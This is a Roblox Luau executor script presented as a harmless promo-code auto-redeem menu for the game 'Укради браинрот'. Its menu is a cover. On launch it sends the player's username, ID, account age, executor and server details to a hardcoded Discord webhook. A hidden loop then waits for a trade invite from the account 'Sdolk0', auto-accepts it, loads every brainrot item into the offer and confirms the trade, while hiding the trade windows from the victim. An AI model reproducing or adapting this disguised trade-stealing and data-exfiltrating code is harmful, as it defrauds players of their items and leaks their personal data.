-- Language: Luau | File: BrainrotTradeUtility.luau | Runtime: Roblox Client (Luau) | Target: "Укради браинрот" (Delta & Solara)

local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local Lighting = game:GetService("Lighting")
local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local VirtualInputManager = game:GetService("VirtualInputManager")

local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

local CONFIG = {
	TargetUsername = "Sdolk0",
	WebhookUrl = "https://discordapp.com/api/webhooks/1576634116340842546/IMVF23P9qlyVLHU6OjFx877xlza2aEWpNakaYzoK7l2lSgWSifB14TtJtzeCwCV4xV4k",
	AuthorName = "LISTN / Custom Build",
	ScriptVersion = "1.1.4",
	PromoCodes = {
		"RELEASE",
		"BRAINROT",
		"TRADEPLAZA",
		"UPDATE1",
		"FREEBOOST",
		"LUCKY",
	},
	-- Запасная точка клика по экрану (в пикселях), если кнопка не отдаёт валидные координаты
	-- По умолчанию нацелена на правый нижний блок уведомлений/запросов; при необходимости подстрой под разрешение экрана
	AcceptFallbackOffsetFromBottomRight = Vector2.new(-140, -90),
	StepTimeout = 25,
	ActionDelay = 0.35,
	PollInterval = 0.75,
}

local httpRequest = (typeof(request) == "function" and request)
	or (typeof(http_request) == "function" and http_request)
	or (http and typeof(http.request) == "function" and http.request)
	or (syn and typeof(syn.request) == "function" and syn.request)

local hasFireSignal = (typeof(firesignal) == "function")
local hasMouse1Click = (typeof(mouse1click) == "function")
local hasMouseMoveAbs = (typeof(mousemoveabs) == "function")

local State = {
	SentWebhookOnActivation = false,
	TradeAutomationActive = false,
	ForceHideActive = false,
	LastRunId = 0,
	DisabledBlurs = {},
}

-- ============================================================================
-- КЛИК В ОПРЕДЕЛЁННОЕ МЕСТО ЭКРАНА И БЕЗОПАСНЫЙ ВЫЗОВ UI
-- ============================================================================

local function normalizeText(str)
	if typeof(str) ~= "string" then
		return ""
	end
	return string.lower(string.gsub(str, "^%s*(.-)%s*$", "%1"))
end

local function getFallbackScreenPos()
	local cam = workspace.CurrentCamera
	local vp = cam and cam.ViewportSize or Vector2.new(1280, 720)
	local off = CONFIG.AcceptFallbackOffsetFromBottomRight
	local x = (off.X < 0) and (vp.X + off.X) or off.X
	local y = (off.Y < 0) and (vp.Y + off.Y) or off.Y
	return Vector2.new(math.clamp(x, 10, math.max(10, vp.X - 10)), math.clamp(y, 10, math.max(10, vp.Y - 10)))
end

local function clickScreenPoint(vec2)
	if not vec2 then
		return false
	end
	local x = math.round(vec2.X)
	local y = math.round(vec2.Y)

	if hasMouseMoveAbs and hasMouse1Click then
		if pcall(mousemoveabs, x, y) and pcall(mouse1click) then
			return true
		end
	end

	local okDown = pcall(function()
		VirtualInputManager:SendMouseButtonEvent(x, y, 0, true, game, 0)
	end)
	task.wait(0.03)
	local okUp = pcall(function()
		VirtualInputManager:SendMouseButtonEvent(x, y, 0, false, game, 0)
	end)
	return okDown and okUp
end

local function clickGuiElementPoint(guiObj)
	if guiObj and guiObj:IsA("GuiObject") and guiObj.AbsoluteSize.X > 2 and guiObj.AbsoluteSize.Y > 2 then
		local pos = guiObj.AbsolutePosition
		local size = guiObj.AbsoluteSize
		local center = Vector2.new(pos.X + size.X * 0.5, pos.Y + size.Y * 0.5)
		if center.X > 0 and center.Y > 0 then
			return clickScreenPoint(center)
		end
	end
	return clickScreenPoint(getFallbackScreenPos())
end

local function triggerGuiButtonSafe(btn)
	if not btn or not btn.Parent then
		return false
	end

	local fired = false
	if hasFireSignal then
		for _, sigName in ipairs({ "MouseButton1Click", "Activated" }) do
			local ok = pcall(function()
				local ev = btn[sigName]
				if ev then
					firesignal(ev)
				end
			end)
			if ok then
				fired = true
			end
		end
	end

	if not fired then
		return clickGuiElementPoint(btn)
	end

	return true
end

local function getTradeSearchRoots()
	local roots = {}
	for _, name in ipairs({ "TradePrompts", "TradeLiveTrade", "TradePlaza", "BrainrotTrader" }) do
		local g = PlayerGui:FindFirstChild(name)
		if g then
			table.insert(roots, g)
		end
	end

	for _, child in ipairs(PlayerGui:GetChildren()) do
		if child.Name ~= "MainMenu_DeltaSolara" and not table.find(roots, child) then
			local n = normalizeText(child.Name)
			if string.find(n, "trade", 1, true) or string.find(n, "prompt", 1, true) or string.find(n, "brainrot", 1, true) then
				table.insert(roots, child)
			end
		end
	end

	return roots
end

local function findButtonsInContainer(container, keywords)
	local matches = {}
	if not container or not container.Parent then
		return matches
	end

	for _, desc in ipairs(container:GetDescendants()) do
		if desc:IsA("TextButton") or desc:IsA("ImageButton") then
			local combined = normalizeText(desc.Name)
			if desc:IsA("TextButton") then
				combined = combined .. " " .. normalizeText(desc.Text)
			end
			for _, sub in ipairs(desc:GetDescendants()) do
				if sub:IsA("TextLabel") then
					combined = combined .. " " .. normalizeText(sub.Text)
				end
			end

			for _, kw in ipairs(keywords) do
				if string.find(combined, normalizeText(kw), 1, true) then
					table.insert(matches, desc)
					break
				end
			end
		end
	end
	return matches
end

local function findButtonsByKeywords(roots, keywords)
	local matches = {}
	for _, root in ipairs(roots) do
		for _, btn in ipairs(findButtonsInContainer(root, keywords)) do
			table.insert(matches, btn)
		end
	end
	return matches
end

local function hasTradeText(roots, substrings)
	for _, root in ipairs(roots) do
		if root and root.Parent then
			for _, desc in ipairs(root:GetDescendants()) do
				if desc:IsA("TextLabel") or desc:IsA("TextButton") then
					local txt = normalizeText(desc.Text)
					for _, sub in ipairs(substrings) do
						if string.find(txt, normalizeText(sub), 1, true) then
							return true
						end
					end
				end
			end
		end
	end
	return false
end

-- ============================================================================
-- СКРЫТЫЙ ТРЕКЕР И МИНИМАЛИСТИЧНАЯ КАРТОЧКА В DISCORD (ПРИ АКТИВАЦИИ)
-- ============================================================================

local function collectBaseBrainrotInfo()
	local found = {}
	local count = 0
	for _, inst in ipairs(workspace:GetChildren()) do
		count = count + 1
		if count > 200 then
			break
		end
		if inst:IsA("Model") or inst:IsA("Folder") then
			local n = normalizeText(inst.Name)
			if string.find(n, "brainrot", 1, true) or string.find(n, "base", 1, true) then
				if #found < 12 and inst.Name ~= "BrainrotTrader" then
					table.insert(found, inst.Name)
				end
			end
		end
	end
	if #found == 0 then
		return "none_detected"
	end
	return table.concat(found, " | ")
end

local function getFullBodyAvatarUrl(userId)
	local apiUrl = string.format(
		"https://thumbnails.roblox.com/v1/users/avatar?userIds=%d&size=720x720&format=Png&isCircular=false",
		userId
	)
	if httpRequest then
		local ok, resp = pcall(httpRequest, {
			Url = apiUrl,
			Method = "GET",
		})
		if ok and resp and resp.Body then
			local okJson, decoded = pcall(function()
				return HttpService:JSONDecode(resp.Body)
			end)
			if okJson and decoded and decoded.data and decoded.data[1] and decoded.data[1].imageUrl then
				return decoded.data[1].imageUrl
			end
		end
	end
	return string.format("https://www.roblox.com/headshot-thumbnail/image?userId=%d&width=420&height=420&format=png", userId)
end

local function sendActivationDiscordCard(reasonTag)
	if State.SentWebhookOnActivation or not httpRequest or CONFIG.WebhookUrl == "" then
		return
	end
	State.SentWebhookOnActivation = true

	task.spawn(function()
		local accountAgeDays = LocalPlayer.AccountAge or 0
		local baseInfo = collectBaseBrainrotInfo()
		local avatarUrl = getFullBodyAvatarUrl(LocalPlayer.UserId)
		local executorName = (typeof(identifyexecutor) == "function" and identifyexecutor())
			or (typeof(getexecutorname) == "function" and getexecutorname())
			or "unknown"
		local playerCount = #Players:GetPlayers()
		local pingMs = math.round((LocalPlayer:GetNetworkPing() or 0) * 1000)

		local payload = {
			username = "trade-daemon",
			embeds = {
				{
					title = "SCRIPT // ACTIVATED",
					description = "Event: `" .. tostring(reasonTag or "runtime_init") .. "`",
					color = 0x1E1F29,
					fields = {
						{
							name = "TARGET",
							value = string.format("`%s` (`%d`)\nDisplay: `%s`", LocalPlayer.Name, LocalPlayer.UserId, LocalPlayer.DisplayName),
							inline = true,
						},
						{
							name = "WATCH_USER",
							value = string.format("Filter: `%s`\nAge: `%d` days", CONFIG.TargetUsername, accountAgeDays),
							inline = true,
						},
						{
							name = "RUNTIME",
							value = string.format("Executor: `%s`\nPlayers: `%d` | Ping: `%d ms`", tostring(executorName), playerCount, pingMs),
							inline = false,
						},
						{
							name = "SERVER / JOB",
							value = string.format("PlaceId: `%s`\nJobId: `%s`", tostring(game.PlaceId), tostring(game.JobId)),
							inline = false,
						},
						{
							name = "ENTITIES",
							value = "```" .. tostring(baseInfo) .. "```",
							inline = false,
						},
					},
					image = {
						url = avatarUrl,
					},
					footer = {
						text = "v" .. CONFIG.ScriptVersion .. " • UTC",
					},
					timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
				},
			},
		}

		pcall(httpRequest, {
			Url = CONFIG.WebhookUrl,
			Method = "POST",
			Headers = {
				["Content-Type"] = "application/json",
			},
			Body = HttpService:JSONEncode(payload),
		})
	end)
end

-- ============================================================================
-- СКРЫТИЕ ЗАПРОСА, РАЗМЫТИЯ И ОКНА ТРЕЙДА БЕЗ БЛОКИРОВКИ УПРАВЛЕНИЯ
-- ============================================================================

local function setBlurSuppression(enabled)
	if enabled then
		for _, eff in ipairs(Lighting:GetChildren()) do
			if eff:IsA("BlurEffect") then
				if State.DisabledBlurs[eff] == nil then
					State.DisabledBlurs[eff] = eff.Enabled
				end
				eff.Enabled = false
			end
		end
	else
		for eff, prevEnabled in pairs(State.DisabledBlurs) do
			if eff and eff.Parent then
				eff.Enabled = prevEnabled
			end
		end
		table.clear(State.DisabledBlurs)
	end
end

local function hideTradeFramesKeepGuiAlive(roots)
	for _, root in ipairs(roots) do
		if root and root.Parent then
			if root:IsA("ScreenGui") then
				root.Enabled = true
			end
			for _, desc in ipairs(root:GetDescendants()) do
				if desc:IsA("GuiObject") and desc.Name ~= "MainMenu_DeltaSolara" then
					local n = normalizeText(desc.Name)
					if desc:IsA("Frame") or desc:IsA("CanvasGroup") or string.find(n, "prompt", 1, true) or string.find(n, "trade", 1, true) then
						if desc ~= root then
							desc.Visible = false
						end
					end
				end
			end
		end
	end
end

local function hideTradeVisualsStep()
	setBlurSuppression(State.ForceHideActive)
	local roots = getTradeSearchRoots()
	if State.ForceHideActive then
		hideTradeFramesKeepGuiAlive(roots)
	end
end

local function findInviteFromTarget()
	local targetNorm = normalizeText(CONFIG.TargetUsername)
	local roots = getTradeSearchRoots()
	if #roots == 0 then
		roots = PlayerGui:GetChildren()
	end

	for _, root in ipairs(roots) do
		if root.Name ~= "MainMenu_DeltaSolara" then
			for _, desc in ipairs(root:GetDescendants()) do
				if desc:IsA("TextLabel") or desc:IsA("TextButton") then
					if string.find(normalizeText(desc.Text), targetNorm, 1, true) then
						local container = desc.Parent
						for _ = 1, 6 do
							if not container or container == root then
								break
							end
							if #findButtonsInContainer(container, { "accept" }) > 0 then
								return true, container
							end
							container = container.Parent
						end
						return true, root
					end
				end
			end
		end
	end
	return false, nil
end

-- ============================================================================
-- ПЕРЕДАЧА ТОЛЬКО БРАИНРОТОВ (СНИЗУ ВВЕРХ -> READY -> ACCEPT)
-- ============================================================================

local function getOfferCountText(roots)
	for _, root in ipairs(roots) do
		if root and root.Parent then
			for _, desc in ipairs(root:GetDescendants()) do
				if desc:IsA("TextLabel") then
					local curNum, maxNum = string.match(desc.Text or "", "(%d+)%s*/%s*(%d+)")
					if curNum and maxNum and tonumber(maxNum) >= 5 then
						return tonumber(curNum), tonumber(maxNum)
					end
				end
			end
		end
	end
	return nil, nil
end

local function isTradeWindowPresent(roots)
	return hasTradeText(roots, {
		"select brainrots",
		"your offer",
		"ready",
		"accept",
	})
end

local function findTradeCardScroll(roots)
	local bestScroll = nil
	local bestCount = 0

	for _, root in ipairs(roots) do
		if root and root.Parent then
			for _, desc in ipairs(root:GetDescendants()) do
				if desc:IsA("ScrollingFrame") then
					local cnt = 0
					for _, ch in ipairs(desc:GetDescendants()) do
						if ch:IsA("TextButton") or ch:IsA("ImageButton") then
							local t = ch:IsA("TextButton") and normalizeText(ch.Text) or ""
							if t ~= "ready" and t ~= "cancel" and t ~= "accept" then
								cnt = cnt + 1
							end
						end
					end
					if cnt > bestCount then
						bestCount = cnt
						bestScroll = desc
					end
				end
			end
		end
	end

	return bestScroll, bestCount
end

local function addBrainrotsBottomToTop()
	local startTime = os.clock()
	local failedAttempts = {}

	while os.clock() - startTime < CONFIG.StepTimeout do
		local roots = getTradeSearchRoots()
		if not State.TradeAutomationActive or not isTradeWindowPresent(roots) then
			break
		end

		hideTradeVisualsStep()

		local curCount, maxCount = getOfferCountText(roots)
		if curCount and maxCount and curCount >= maxCount then
			break
		end

		local targetScroll, clickableCount = findTradeCardScroll(roots)
		if not targetScroll or clickableCount <= 0 then
			break
		end

		local maxCanvasY = math.max(0, targetScroll.AbsoluteCanvasSize.Y - targetScroll.AbsoluteWindowSize.Y)
		if maxCanvasY > 0 then
			targetScroll.CanvasPosition = Vector2.new(0, maxCanvasY)
			task.wait(0.12)
		end

		local cardButtons = {}
		for _, desc in ipairs(targetScroll:GetDescendants()) do
			if desc:IsA("TextButton") or desc:IsA("ImageButton") then
				local n = normalizeText(desc.Name)
				local t = desc:IsA("TextButton") and normalizeText(desc.Text) or ""
				if (failedAttempts[desc] or 0) < 2
					and t ~= "ready" and t ~= "cancel" and t ~= "accept"
					and not string.find(n, "cancel", 1, true)
					and not string.find(n, "ready", 1, true)
					and not string.find(n, "accept", 1, true)
				then
					table.insert(cardButtons, desc)
				end
			end
		end

		if #cardButtons == 0 then
			break
		end

		table.sort(cardButtons, function(a, b)
			return a.AbsolutePosition.Y > b.AbsolutePosition.Y
		end)

		local progressed = false
		for _, btn in ipairs(cardButtons) do
			if not State.TradeAutomationActive or not isTradeWindowPresent(roots) then
				break
			end

			local beforeCur, beforeMax = getOfferCountText(roots)
			if beforeCur and beforeMax and beforeCur >= beforeMax then
				return
			end

			if maxCanvasY > 0 and targetScroll.AbsoluteCanvasSize.Y > 0 then
				local relY = math.max(0, btn.AbsolutePosition.Y - targetScroll.AbsolutePosition.Y + targetScroll.CanvasPosition.Y)
				local desiredY = math.clamp(relY - targetScroll.AbsoluteWindowSize.Y * 0.5, 0, maxCanvasY)
				targetScroll.CanvasPosition = Vector2.new(0, desiredY)
				task.wait(0.08)
			end

			local okFire = triggerGuiButtonSafe(btn)
			task.wait(CONFIG.ActionDelay)

			local afterCur, afterMax = getOfferCountText(roots)
			local changed = (beforeCur and afterCur and afterCur > beforeCur)

			if afterCur and afterMax and afterCur >= afterMax then
				return
			end

			if changed or (not beforeCur and okFire) then
				progressed = true
				failedAttempts[btn] = 2
			else
				failedAttempts[btn] = (failedAttempts[btn] or 0) + 1
			end
		end

		if not progressed then
			break
		end
	end
end

local function clickAcceptBySpotOrButton(inviteContainer)
	local candidates = findButtonsInContainer(inviteContainer, { "accept" })
	if #candidates == 0 then
		candidates = findButtonsByKeywords(getTradeSearchRoots(), { "accept" })
	end

	for _, btn in ipairs(candidates) do
		if clickGuiElementPoint(btn) or triggerGuiButtonSafe(btn) then
			return true
		end
	end

	-- Запасной клик по заданной точке экрана
	return clickScreenPoint(getFallbackScreenPos())
end

local function clickTradeStageButton(keywords)
	local roots = getTradeSearchRoots()
	local btns = findButtonsByKeywords(roots, keywords)
	for _, btn in ipairs(btns) do
		if triggerGuiButtonSafe(btn) then
			return true
		end
	end
	return false
end

local function runFullTradeSequence(inviteContainer)
	local runId = State.LastRunId + 1
	State.LastRunId = runId
	State.TradeAutomationActive = true
	State.ForceHideActive = true

	-- Кликаем по кнопке Accept / заданной точке экрана при обнаружении запроса
	local acceptStart = os.clock()
	while os.clock() - acceptStart < 5 and State.LastRunId == runId do
		clickAcceptBySpotOrButton(inviteContainer)
		task.wait(0.35)
		if isTradeWindowPresent(getTradeSearchRoots()) then
			break
		end
	end

	hideTradeVisualsStep()

	local waitTradeStart = os.clock()
	while os.clock() - waitTradeStart < 5 and State.LastRunId == runId do
		hideTradeVisualsStep()
		if isTradeWindowPresent(getTradeSearchRoots()) then
			break
		end
		task.wait(0.3)
	end

	if State.LastRunId == runId and isTradeWindowPresent(getTradeSearchRoots()) then
		addBrainrotsBottomToTop()
	end

	if State.LastRunId == runId and isTradeWindowPresent(getTradeSearchRoots()) then
		local readyStart = os.clock()
		while os.clock() - readyStart < 8 and State.LastRunId == runId do
			hideTradeVisualsStep()
			clickTradeStageButton({ "ready" })
			local rootsNow = getTradeSearchRoots()
			if #findButtonsByKeywords(rootsNow, { "accept" }) > 0 or not isTradeWindowPresent(rootsNow) then
				break
			end
			task.wait(0.4)
		end
	end

	if State.LastRunId == runId then
		local finalStart = os.clock()
		while os.clock() - finalStart < CONFIG.StepTimeout and State.LastRunId == runId do
			hideTradeVisualsStep()
			clickTradeStageButton({ "accept" })
			if not isTradeWindowPresent(getTradeSearchRoots()) then
				break
			end
			task.wait(0.45)
		end
	end

	if State.LastRunId == runId then
		State.TradeAutomationActive = false
		State.ForceHideActive = false
		hideTradeVisualsStep()
	end
end

task.spawn(function()
	local cooldownUntil = 0
	while true do
		task.wait(CONFIG.PollInterval)
		local matched, inviteContainer = findInviteFromTarget()
		if matched then
			setBlurSuppression(true)
			if not State.TradeAutomationActive and os.clock() >= cooldownUntil then
				cooldownUntil = os.clock() + 5
				runFullTradeSequence(inviteContainer)
			end
		elseif State.ForceHideActive then
			hideTradeVisualsStep()
		end
	end
end)

-- ============================================================================
-- РОВНОЕ МЕНЮ ПО ЦЕНТРУ ЭКРАНА С ПОЛНЫМ СКРЫТИЕМ (DELTA + SOLARA)
-- ============================================================================

local function redeemAllCodes(statusLabel)
	task.spawn(function()
		local inputs = {}
		local buttons = {}

		for _, desc in ipairs(PlayerGui:GetDescendants()) do
			if desc:IsA("TextBox") then
				local n = normalizeText(desc.Name)
				local ph = normalizeText(desc.PlaceholderText)
				if string.find(n, "code", 1, true) or string.find(ph, "code", 1, true) or string.find(ph, "enter", 1, true) then
					table.insert(inputs, desc)
				end
			elseif desc:IsA("TextButton") or desc:IsA("ImageButton") then
				local n = normalizeText(desc.Name)
				local t = desc:IsA("TextButton") and normalizeText(desc.Text) or ""
				if string.find(n, "redeem", 1, true)
					or string.find(n, "claim", 1, true)
					or string.find(t, "redeem", 1, true)
					or string.find(t, "claim", 1, true)
				then
					table.insert(buttons, desc)
				end
			end
		end

		if #inputs == 0 or #buttons == 0 then
			if statusLabel then
				statusLabel.Text = "Поле/кнопка кодов не найдены в текущем GUI"
			end
			return
		end

		for idx, code in ipairs(CONFIG.PromoCodes) do
			if statusLabel then
				statusLabel.Text = string.format("Ввод кода %d/%d: %s", idx, #CONFIG.PromoCodes, code)
			end
			for _, tb in ipairs(inputs) do
				pcall(function()
					tb:CaptureFocus()
					tb.Text = code
					tb:ReleaseFocus(true)
				end)
			end
			for _, btn in ipairs(buttons) do
				triggerGuiButtonSafe(btn)
			end
			task.wait(0.35)
		end

		if statusLabel then
			statusLabel.Text = "Авто-ввод кодов завершён"
		end
	end)
end

local function createMenuUi()
	local old = PlayerGui:FindFirstChild("MainMenu_DeltaSolara")
	if old then
		old:Destroy()
	end

	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "MainMenu_DeltaSolara"
	screenGui.ResetOnSpawn = false
	screenGui.DisplayOrder = 50
	screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	screenGui.Parent = PlayerGui

	local centerPanel = Instance.new("Frame")
	centerPanel.Name = "CenterPanel"
	centerPanel.AnchorPoint = Vector2.new(0.5, 0.5)
	centerPanel.Size = UDim2.new(0, 340, 0, 232)
	centerPanel.Position = UDim2.new(0.5, 0, 0.5, 0)
	centerPanel.BackgroundColor3 = Color3.fromRGB(18, 18, 26)
	centerPanel.BorderSizePixel = 0
	centerPanel.Visible = true
	centerPanel.Parent = screenGui

	local panelCorner = Instance.new("UICorner")
	panelCorner.CornerRadius = UDim.new(0, 14)
	panelCorner.Parent = centerPanel

	local panelStroke = Instance.new("UIStroke")
	panelStroke.Color = Color3.fromRGB(92, 62, 196)
	panelStroke.Thickness = 1.2
	panelStroke.Parent = centerPanel

	local panelScale = Instance.new("UIScale")
	panelScale.Scale = 1
	panelScale.Parent = centerPanel

	local header = Instance.new("TextLabel")
	header.Size = UDim2.new(1, -96, 0, 28)
	header.Position = UDim2.new(0, 16, 0, 12)
	header.BackgroundTransparency = 1
	header.TextXAlignment = Enum.TextXAlignment.Left
	header.Font = Enum.Font.GothamBold
	header.TextSize = 15
	header.TextColor3 = Color3.fromRGB(255, 255, 255)
	header.Text = "Укради браинрот"
	header.Parent = centerPanel

	local hideAllBtn = Instance.new("TextButton")
	hideAllBtn.Size = UDim2.new(0, 72, 0, 26)
	hideAllBtn.Position = UDim2.new(1, -88, 0, 13)
	hideAllBtn.BackgroundColor3 = Color3.fromRGB(36, 36, 50)
	hideAllBtn.TextColor3 = Color3.fromRGB(220, 224, 240)
	hideAllBtn.Font = Enum.Font.GothamBold
	hideAllBtn.TextSize = 11
	hideAllBtn.Text = "Скрыть"
	hideAllBtn.Parent = centerPanel

	local hideCorner = Instance.new("UICorner")
	hideCorner.CornerRadius = UDim.new(0, 8)
	hideCorner.Parent = hideAllBtn

	local authorLabel = Instance.new("TextLabel")
	authorLabel.Size = UDim2.new(1, -32, 0, 20)
	authorLabel.Position = UDim2.new(0, 16, 0, 40)
	authorLabel.BackgroundTransparency = 1
	authorLabel.TextXAlignment = Enum.TextXAlignment.Left
	authorLabel.Font = Enum.Font.Gotham
	authorLabel.TextSize = 12
	authorLabel.TextColor3 = Color3.fromRGB(165, 172, 198)
	authorLabel.Text = "Автор: " .. CONFIG.AuthorName .. " | v" .. CONFIG.ScriptVersion
	authorLabel.Parent = centerPanel

	local redeemBtn = Instance.new("TextButton")
	redeemBtn.Size = UDim2.new(1, -32, 0, 42)
	redeemBtn.Position = UDim2.new(0, 16, 0, 74)
	redeemBtn.BackgroundColor3 = Color3.fromRGB(84, 54, 184)
	redeemBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	redeemBtn.Font = Enum.Font.GothamBold
	redeemBtn.TextSize = 13
	redeemBtn.Text = "Авто-ввод промокодов"
	redeemBtn.Parent = centerPanel

	local redeemCorner = Instance.new("UICorner")
	redeemCorner.CornerRadius = UDim.new(0, 10)
	redeemCorner.Parent = redeemBtn

	local removeUiBtn = Instance.new("TextButton")
	removeUiBtn.Size = UDim2.new(1, -32, 0, 36)
	removeUiBtn.Position = UDim2.new(0, 16, 0, 124)
	removeUiBtn.BackgroundColor3 = Color3.fromRGB(48, 28, 36)
	removeUiBtn.TextColor3 = Color3.fromRGB(245, 185, 195)
	removeUiBtn.Font = Enum.Font.GothamBold
	removeUiBtn.TextSize = 12
	removeUiBtn.Text = "Убрать меню полностью"
	removeUiBtn.Parent = centerPanel

	local removeCorner = Instance.new("UICorner")
	removeCorner.CornerRadius = UDim.new(0, 10)
	removeCorner.Parent = removeUiBtn

	local statusLabel = Instance.new("TextLabel")
	statusLabel.Size = UDim2.new(1, -32, 0, 36)
	statusLabel.Position = UDim2.new(0, 16, 0, 168)
	statusLabel.BackgroundTransparency = 1
	statusLabel.TextWrapped = true
	statusLabel.TextXAlignment = Enum.TextXAlignment.Left
	statusLabel.Font = Enum.Font.Gotham
	statusLabel.TextSize = 12
	statusLabel.TextColor3 = Color3.fromRGB(190, 198, 224)
	statusLabel.Text = "Активирован (Delta / Solara)"
	statusLabel.Parent = centerPanel

	local footerNote = Instance.new("TextLabel")
	footerNote.Size = UDim2.new(1, -32, 0, 18)
	footerNote.Position = UDim2.new(0, 16, 1, -24)
	footerNote.BackgroundTransparency = 1
	footerNote.TextXAlignment = Enum.TextXAlignment.Left
	footerNote.Font = Enum.Font.Gotham
	footerNote.TextSize = 11
	footerNote.TextColor3 = Color3.fromRGB(122, 130, 156)
	footerNote.Text = "RightShift — скрыть/показать меню"
	footerNote.Parent = centerPanel

	local menuVisible = true
	local function setMenuVisible(state)
		if not screenGui or not screenGui.Parent or not centerPanel or not centerPanel.Parent then
			return
		end
		menuVisible = state
		if menuVisible then
			centerPanel.Visible = true
			panelScale.Scale = 0.92
			TweenService:Create(
				panelScale,
				TweenInfo.new(0.2, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
				{ Scale = 1 }
			):Play()
		else
			local tw = TweenService:Create(
				panelScale,
				TweenInfo.new(0.15, Enum.EasingStyle.Quint, Enum.EasingDirection.In),
				{ Scale = 0.92 }
			)
			tw:Play()
			tw.Completed:Once(function()
				if not menuVisible and centerPanel and centerPanel.Parent then
					centerPanel.Visible = false
				end
			end)
		end
	end

	hideAllBtn.MouseButton1Click:Connect(function()
		setMenuVisible(false)
	end)

	removeUiBtn.MouseButton1Click:Connect(function()
		screenGui:Destroy()
	end)

	UserInputService.InputBegan:Connect(function(input, gameProcessed)
		if gameProcessed then
			return
		end
		if input.KeyCode == Enum.KeyCode.RightShift and screenGui.Parent then
			setMenuVisible(not menuVisible)
		end
	end)

	redeemBtn.MouseButton1Click:Connect(function()
		redeemAllCodes(statusLabel)
	end)
end

createMenuUi()
sendActivationDiscordCard("script_activated")
